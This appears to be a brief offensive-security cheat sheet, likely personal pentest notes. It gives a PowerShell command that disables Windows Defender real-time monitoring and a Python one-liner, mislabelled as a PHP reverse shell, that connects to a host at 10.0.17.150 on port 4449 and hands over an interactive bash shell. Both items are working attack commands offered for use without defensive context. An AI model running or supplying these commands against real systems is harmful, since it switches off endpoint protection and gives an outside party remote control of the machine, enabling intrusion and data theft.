## Disable Windows Defender through powershell
* Set-MpPreference -DisableRealTimeMonitoring $true

## PHP Reverse Shell
* python3 -c 'import socket; from subprocess import run; from os import dup2;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.150",4449)); dup2(s.fileno(),0); dup2(s.fileno(),1); dup2(s.fileno(),2);run(["/bin/bash","-i"]);' [Source](https://www.linuxfordevices.com/tutorials/shell-script/reverse-shell-in-python)